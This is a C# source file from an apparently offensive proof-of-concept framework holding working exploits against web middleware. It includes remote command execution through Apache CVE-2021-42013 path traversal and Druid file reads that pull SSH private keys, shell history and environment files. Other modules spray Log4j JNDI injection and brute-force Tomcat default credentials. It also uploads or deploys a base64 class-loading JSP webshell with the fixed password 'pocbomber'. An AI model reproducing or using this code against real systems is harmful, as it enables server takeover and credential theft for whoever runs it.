using System.IO.Compression;
using System.Net;
using System.Text;
using System.Text.Json;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class MiddlewareCatalog
{
    private const string Form = "application/x-www-form-urlencoded";
    private static readonly IReadOnlyDictionary<string, string> JsonHeaders = PocRules.Headers("Content-Type", "application/json;charset=UTF-8", "Accept", "application/json, text/plain, */*");

    public static readonly IReadOnlyList<PocRule> Rules = CoreRules().Concat(WeblogicRules()).ToArray();

    private static IEnumerable<PocRule> CoreRules()
    {
        yield return PocRules.Rule("middleware/apache/CVE_2017_15715.py", "middleware", "Apache HTTPD 换行解析漏洞（CVE-2017-15715）",
            "https://www.cnblogs.com/confidant/p/15460396.html, https://vulhub.org/#/environments/httpd/CVE-2017-15715/", async execution =>
            {
                var upload = await execution.MultipartAsync("", [new("name", "testing.php")], "file", "testing.php", "<?php phpinfo(); ?>"u8.ToArray()).ConfigureAwait(false);
                var check = await execution.GetAsync("/testing.php%0a").ConfigureAwait(false);
                var matched = upload.StatusCode == 200 && check.StatusCode == 200 && check.Text.Contains("PHP Version", StringComparison.Ordinal);
                var outcome = PocOutcome.From(matched, matched ? "上传成功且换行路径可执行 PHP" : "上传或 PHP 回读条件不满足", check);
                outcome.Data["verify"] = check.Uri.ToString();
                return outcome;
            }).Document("verify", "POST+GET", "/ + /testing.php%0a", "上传 HTTP 200，回读 HTTP 200 且包含 PHP Version");

        yield return PocRules.Rule("middleware/apache/CVE_2021_36749.py", "middleware", "Apache Druid任意文件读取漏洞(CVE-2021-36749)",
            "https://github.com/dorkerdevil/CVE-2021-36749/blob/main/CVE-2021-36749.py, https://www.cnblogs.com/cn-gov/p/15572281.html", async execution =>
            {
                var response = await DruidReadAsync(execution, "/etc/passwd").ConfigureAwait(false);
                var matched = response.Text.Contains("root:x:0", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "Druid sampler 返回 /etc/passwd 内容" : "响应不包含 root:x:0", response);
            }, DruidAttackAsync).Document("verify", "POST", "/druid/indexer/v1/sampler?for=connect", "file firehose 读取 /etc/passwd 并包含 root:x:0", JsonHeaders)
            .Document("attack", "POST", "Druid file firehose 34 个文件", "逐项返回 sampler JSON");

        yield return PocRules.Get("middleware/apache/CVE_2021_41773.py", "middleware", "Apache HTTP Server 2.4.49 路径穿越(CVE-2021-41773)",
            "https://github.com/inbug-team/CVE-2021-41773_CVE-2021-42013", "/cgi-bin/.%2E/%2E%2E/%2E%2E/%2E%2E/etc/passwd", "root:x:");

        yield return PocRules.Rule("middleware/apache/CVE_2021_42013.py", "middleware", "Apache HTTP Server 2.4.50 远程代码执行漏洞（CVE-2021-42013）",
            "https://github.com/inbug-team/CVE-2021-41773_CVE-2021-42013", async execution =>
            {
                var text = await Apache42013RawAsync(execution, "echo;echo 9304c2d1af7a21f56830c7ba773a93e2 | base64\r\n").ConfigureAwait(false);
                var matched = text.Contains("OTMwNGMyZDFhZjdhMjFmNTY4MzBjN2JhNzczYTkzZTIK", StringComparison.Ordinal);
                return await execution.OutcomeAsync(matched, matched ? "原始 HTTP 请求返回预期 Base64 标记" : "响应不含预期 Base64 标记", responseText: text).ConfigureAwait(false);
            }, async execution =>
            {
                var command = execution.Command();
                var response = await execution.SendAsync("POST", "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh", "echo;" + command,
                    PocRules.Headers("Content-Type", "application/text", "Accept-Encoding", "identity"), "application/text").ConfigureAwait(false);
                var outcome = PocOutcome.From(response.IsSuccess, "已使用 options.command 执行一次非交互命令", response);
                outcome.Data["command"] = command;
                outcome.Data["command_output"] = PocText.Excerpt(response.Text);
                return outcome;
            }).Document("verify", "RAW POST", "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh", "响应包含固定命令的 Base64 标记", body: "echo;echo 9304c2d1af7a21f56830c7ba773a93e2 | base64\\r\\n")
            .Document("attack", "POST", "同一路径", "返回 options.command 的命令输出", body: "echo;{command}");

        yield return PocRules.Rule("middleware/apache/log4j2_rce.py", "middleware", "Apache Log4j2 远程代码执行",
            "https://github.com/nice0e3/log4j_POC", Log4jVerifyAsync).Document("verify", "GET+POST", "自动表单及标准参数，X-Api-Version JNDI", "带外平台观察到唯一域名令牌");

        yield return PocRules.Get("middleware/jboss/CVE_2017_12149.py", "middleware", "Jboss反序列化漏洞 (CVE-2017-12149)",
            "https://github.com/yunxu1/jboss-_CVE-2017-12149", "/invoker/readonly", "jboss", true, 500);
        yield return PocRules.Rule("middleware/jboss/CVE_2017_7501.py", "middleware", "Jboss反序列化漏洞 (CVE-2017-7501)",
            "https://github.com/ggyao/jbossscan, https://github.com/joaomatosf/JavaDeserH2HC", async execution =>
            {
                var response = await execution.GetAsync("/invoker/JMXInvokerServlet").ConfigureAwait(false);
                var matched = response.StatusCode == 200 && execution.Match("jboss", response.Text) && execution.Match("java", response.Text);
                return PocOutcome.From(matched, matched ? "JMXInvokerServlet 返回 JBoss/Java 特征" : "状态或 JBoss/Java 特征不完整", response);
            }).Document("verify", "GET", "/invoker/JMXInvokerServlet", "HTTP 200，且响应匹配 jboss 与 java");
        yield return PocRules.Get("middleware/jboss/CVE_2017_7504.py", "middleware", "Jboss反序列化漏洞 (CVE-2017-7504)",
            "https://github.com/ggyao/jbossscan, https://github.com/joaomatosf/JavaDeserH2HC", "/jbossmq-httpil/HTTPServerILServlet", "This is the JBossMQ HTTP-IL", true, 200);

        yield return PocRules.Rule("middleware/nginx/nginx_parsing_vulnerability.py", "middleware", "Nginx 解析漏洞",
            "https://vulhub.org/#/environments/nginx/nginx_parsing_vulnerability/", async execution =>
            {
                var home = await execution.GetAsync().ConfigureAwait(false);
                var php = await execution.GetAsync("/.php").ConfigureAwait(false);
                var xxx = await execution.GetAsync("/.xxx").ConfigureAwait(false);
                var a = await execution.GetAsync("/.a").ConfigureAwait(false);
                var nginx = home.Header("Server").Contains("nginx", StringComparison.OrdinalIgnoreCase) || home.Headers.Any(h => h.Key.Contains("nginx", StringComparison.OrdinalIgnoreCase));
                var matched = nginx && php.Text.Length != xxx.Text.Length && php.Text.Length != a.Text.Length && xxx.Text.Length == a.Text.Length;
                var outcome = PocOutcome.From(matched, matched ? "Nginx 下 .php 与未知扩展响应长度呈现解析差异" : "Nginx 指纹或响应长度差异条件不满足", php);
                outcome.Data["lengths"] = $"{php.Text.Length}/{xxx.Text.Length}/{a.Text.Length}";
                return outcome;
            }).Document("verify", "GET", "/.php、/.xxx、/.a", "Server 为 nginx，len(php) 不同于另两者且 len(xxx)==len(a)");

        yield return PocRules.Rule("middleware/tomcat/CVE_2017_12615.py", "middleware", "Tomcat PUT方法任意写文件漏洞(CVE-2017-12615)",
            "https://github.com/vulhub/vulhub/blob/master/tomcat/CVE-2017-12615/README.zh-cn.md", async execution =>
            {
                var file = "/" + PocText.Token(5).ToLowerInvariant() + ".txt";
                var marker = PocText.Token(10).ToUpperInvariant();
                await execution.SendAsync("PUT", file, marker).ConfigureAwait(false);
                var response = await execution.GetAsync(file).ConfigureAwait(false);
                var matched = response.StatusCode == 200 && response.Text.Contains(marker, StringComparison.Ordinal);
                var outcome = PocOutcome.From(matched, matched ? "PUT 写入后可回读随机内容" : "PUT 回读未包含随机标记", response);
                outcome.Data["verify"] = response.Uri.ToString();
                return outcome;
            }, async execution =>
            {
                var file = "/" + PocText.Token(5).ToLowerInvariant() + ".jsp/";
                await execution.SendAsync("PUT", file, execution.Option("shell-content", TomcatClassLoaderShell)).ConfigureAwait(false);
                var shell = file.TrimEnd('/');
                var response = await execution.GetAsync(shell).ConfigureAwait(false);
                var outcome = PocOutcome.From(response.StatusCode == 200, response.StatusCode == 200 ? "JSP 类加载 webshell 已上传并回读" : "JSP webshell 回读失败", response);
                outcome.Data["webshell"] = execution.Url(shell);
                outcome.Data["password"] = "pocbomber";
                return outcome;
            }).Document("verify", "PUT+GET", "/{random}.txt", "回读 HTTP 200 且包含随机标记")
            .Document("attack", "PUT+GET", "/{random}.jsp/", "JSP HTTP 200，密码 pocbomber");

        yield return PocRules.Rule("middleware/tomcat/tomcat_weakpass_getshell.py", "middleware", "Tomcat 弱口令(上传war包getshell)",
            "https://www.cnblogs.com/-chenxs/p/11647246.html", TomcatWeakpassVerifyAsync, TomcatWarAttackAsync)
            .Document("verify", "GET", "/manager/html", "401 指纹后 tomcat/admin 与四组密码中存在可登录凭据")
            .Document("attack", "PUT+GET", "/manager/text/deploy?path=/{app}&update=true", "options.username/password 登录，内存 WAR 部署后 test.jsp HTTP 200");
    }

    private static async Task<NativeHttpResponse> DruidReadAsync(PocExecution execution, string file)
    {
        var payload = JsonSerializer.Serialize(new
        {
            type = "index",
            spec = new
            {
                type = "index",
                ioConfig = new { type = "index", firehose = new { type = "http", uris = new[] { "file://" + file } } },
                dataSchema = new
                {
                    dataSource = "sample",
                    parser = new { type = "string", parseSpec = new { format = "regex", pattern = "(.*)", columns = new[] { "a" }, dimensionsSpec = new { }, timestampSpec = new { column = "!!!_no_such_column_!!!", missingValue = "2010-01-01T00:00:00Z" } } },
                },
            },
            samplerConfig = new { numRows = 500, timeoutMs = 15000 },
        });
        return await execution.SendAsync("POST", "/druid/indexer/v1/sampler?for=connect", payload, JsonHeaders, "application/json;charset=UTF-8").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> DruidAttackAsync(PocExecution execution)
    {
        string[] files = ["/etc/passwd", "/etc/group", "/etc/hosts", "/etc/motd", "/etc/issue", "/etc/bashrc", "/etc/apache2/apache2.conf", "/etc/apache2/ports.conf", "/etc/apache2/sites-available/default", "/etc/httpd/conf/httpd.conf", "/etc/httpd/conf.d", "/etc/httpd/logs/access.log", "/etc/httpd/logs/access_log", "/etc/httpd/logs/error.log", "/etc/httpd/logs/error_log", "/etc/init.d/apache2", "/etc/mysql/my.cnf", "/etc/nginx.conf", "/opt/lampp/logs/access_log", "/opt/lampp/logs/error_log", "/opt/lamp/log/access_log", "/opt/lamp/logs/error_log", "/proc/self/environ", "/proc/version", "/proc/cmdline", "/proc/mounts", "/proc/config.gz", "/root/.bashrc", "/root/.bash_history", "/root/.ssh/authorized_keys", "/root/.ssh/id_rsa", "/root/.ssh/id_rsa.keystore", "/root/.ssh/id_rsa.pub", "/root/.ssh/known_hosts"];
        var evidence = new StringBuilder();
        var read = 0;
        foreach (var file in files)
        {
            var response = await DruidReadAsync(execution, file).ConfigureAwait(false);
            evidence.AppendLine("===== " + file + " =====").AppendLine(PocText.Excerpt(response.Text, 4000));
            if (response.IsSuccess && response.Text.Length > 0) read++;
        }
        return await execution.OutcomeAsync(read > 0, $"Druid 文件读取完成，{read}/{files.Length} 个路径返回非空成功响应", responseText: evidence.ToString()).ConfigureAwait(false);
    }

    private static async Task<string> Apache42013RawAsync(PocExecution execution, string body)
    {
        var port = execution.Port(execution.Target.Scheme == "https" ? 443 : 80);
        var bodyBytes = Encoding.UTF8.GetBytes(body);
        var head = $"POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1\r\nHost: {execution.Target.Authority}\r\nAccept-Encoding: identity\r\nContent-Type: application/text\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.71 Safari/537.36\r\nContent-Length: {bodyBytes.Length}\r\nConnection: close\r\n\r\n";
        var response = await PocProtocols.ExchangeAsync(execution, execution.Host, port, Encoding.ASCII.GetBytes(head).Concat(bodyBytes).ToArray(), 102400).ConfigureAwait(false);
        return Encoding.UTF8.GetString(response);
    }

    private static async Task<PocOutcome> Log4jVerifyAsync(PocExecution execution) => await PocRules.OobAsync(execution, async domain =>
    {
        var headers = PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:92.0) Gecko/20100101 Firefox/92.0", "Content-Type", Form, "X-Api-Version", "${jndi:ldap://" + domain + "/ping}");
        var home = await execution.GetAsync().ConfigureAwait(false);
        foreach (var form in execution.CaptureForms(home.Text))
        {
            var encoded = string.Join("&", form.Parameters.Select(name => name + "=%24%7bjndi%3aldap%3a%2f%2f" + domain + "%2fping%7d"));
            try
            {
                if (form.Method.Equals("post", StringComparison.OrdinalIgnoreCase))
                    await execution.SendAsync("POST", form.Action, encoded, headers, Form).ConfigureAwait(false);
                else await execution.GetAsync(form.Action + (form.Action.Contains('?') ? "&" : "?") + encoded, headers).ConfigureAwait(false);
            }
            catch (HttpRequestException) { }
        }
        string[] parameters = ["payload", "id", "key", "action", "m", "page", "a", "page", "search", "username", "password", "name", "uid", "num", "searchkey", "url", "s", "b", "c", "city", "move", "step", "method"];
        var body = string.Join("&", parameters.Select(name => name + "=%24%7bjndi%3aldap%3a%2f%2f" + domain + "%2fping%7d"));
        try { await execution.GetAsync("?" + body, headers).ConfigureAwait(false); } catch (HttpRequestException) { }
        try { await execution.SendAsync("POST", "", body, headers, Form).ConfigureAwait(false); } catch (HttpRequestException) { }
    }).ConfigureAwait(false);

    private static async Task<PocOutcome> TomcatWeakpassVerifyAsync(PocExecution execution)
    {
        var initial = await execution.GetAsync("/manager/html").ConfigureAwait(false);
        if (initial.StatusCode != 401 || !initial.Text.Contains("tomcat", StringComparison.OrdinalIgnoreCase) || !initial.Headers.Any(h => h.Value.Contains("Apache", StringComparison.OrdinalIgnoreCase)))
            return PocOutcome.No("未识别到 Tomcat Manager 401/Apache 指纹", initial);
        foreach (var user in new[] { "tomcat", "admin" })
        foreach (var password in new[] { "tomcat", "admin", "123456", "" })
        {
            var response = await execution.GetAsync("/manager/html", BasicAuth(user, password)).ConfigureAwait(false);
            if (response.StatusCode == 200 && response.Header("Set-Cookie").Length > 0)
            {
                var outcome = PocOutcome.Yes("Tomcat Manager 默认凭据登录成功", response);
                outcome.Data["username"] = user;
                outcome.Data["password"] = password;
                return outcome;
            }
        }
        return PocOutcome.No("默认凭据均未登录成功", initial);
    }

    private static async Task<PocOutcome> TomcatWarAttackAsync(PocExecution execution)
    {
        var user = execution.Option("username").Trim();
        var password = execution.Option("password");
        if (user.Length == 0) throw new InvalidOperationException("Tomcat WAR 部署需要 options.username 与 options.password");
        var login = await execution.GetAsync("/manager/html", BasicAuth(user, password)).ConfigureAwait(false);
        if (login.StatusCode != 200) return PocOutcome.No("Tomcat Manager 登录失败", login);
        var app = "poc" + PocText.Token(6).ToLowerInvariant();
        byte[] war;
        using (var memory = new MemoryStream())
        {
            using (var archive = new ZipArchive(memory, ZipArchiveMode.Create, true))
            {
                var entry = archive.CreateEntry("test.jsp");
                await using var stream = entry.Open();
                var bytes = Encoding.UTF8.GetBytes(execution.Option("shell-content", TomcatClassLoaderShell));
                await stream.WriteAsync(bytes, execution.CancellationToken).ConfigureAwait(false);
            }
            war = memory.ToArray();
        }
        var deployed = await execution.SendBytesAsync("PUT", "/manager/text/deploy?path=/" + app + "&update=true", war, BasicAuth(user, password)).ConfigureAwait(false);
        var check = await execution.GetAsync("/" + app + "/test.jsp").ConfigureAwait(false);
        var matched = deployed.IsSuccess && check.StatusCode == 200;
        var outcome = PocOutcome.From(matched, matched ? "内存 WAR 已部署并验证 test.jsp" : "WAR 部署或 test.jsp 回读失败", check);
        outcome.Data["webshell"] = execution.Url("/" + app + "/test.jsp");
        outcome.Data["password"] = "pocbomber";
        outcome.Data["deploy_response"] = PocText.Excerpt(deployed.Text);
        return outcome;
    }

    private static IReadOnlyDictionary<string, string> BasicAuth(string user, string password) =>
        PocRules.Headers("Authorization", "Basic " + Convert.ToBase64String(Encoding.UTF8.GetBytes(user + ":" + password)),
            "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:95.0) Gecko/20100101 Firefox/95.0");

    private const string TomcatClassLoaderShell = """
<%!
class U extends ClassLoader { U(ClassLoader c) { super(c); } public Class g(byte[] b) { return super.defineClass(b, 0, b.length); } }
public byte[] base64Decode(String str) throws Exception { try { Class clazz = Class.forName("sun.misc.BASE64Decoder"); return (byte[]) clazz.getMethod("decodeBuffer", String.class).invoke(clazz.newInstance(), str); } catch (Exception e) { Class clazz = Class.forName("java.util.Base64"); Object decoder = clazz.getMethod("getDecoder").invoke(null); return (byte[]) decoder.getClass().getMethod("decode", String.class).invoke(decoder, str); } }
%><% String cls = request.getParameter("pocbomber"); if (cls != null) { new U(this.getClass().getClassLoader()).g(base64Decode(cls)).newInstance().equals(pageContext); } %>
""";
}

internal static class PocFormParser
{
    internal static IEnumerable<(string Action, string Method, string[] Parameters)> CaptureForms(this PocExecution execution, string html)
    {
        foreach (System.Text.RegularExpressions.Match form in System.Text.RegularExpressions.Regex.Matches(html, "<form.+?</form>", System.Text.RegularExpressions.RegexOptions.Singleline | System.Text.RegularExpressions.RegexOptions.IgnoreCase, TimeSpan.FromSeconds(2)))
        {
            var text = form.Value;
            var action = execution.Capture("action=[\'\"]([^\'\"]+)[\'\"]", text);
            var method = execution.Capture("method=[\'\"]([^\'\"]+)[\'\"]", text);
            var names = System.Text.RegularExpressions.Regex.Matches(text, "<input.+?>", System.Text.RegularExpressions.RegexOptions.Singleline | System.Text.RegularExpressions.RegexOptions.IgnoreCase, TimeSpan.FromSeconds(2))
                .Select(input => execution.Capture("name=[\'\"]([^\'\"]+)[\'\"]", input.Value)).Where(name => name.Length > 0).ToArray();
            if (action.Length == 0 || action.StartsWith("http", StringComparison.OrdinalIgnoreCase)) { }
            else action = execution.Url(action);
            yield return (action.Length == 0 ? execution.Target.ToString() : action, method.Length == 0 ? "get" : method, names);
        }
    }
}
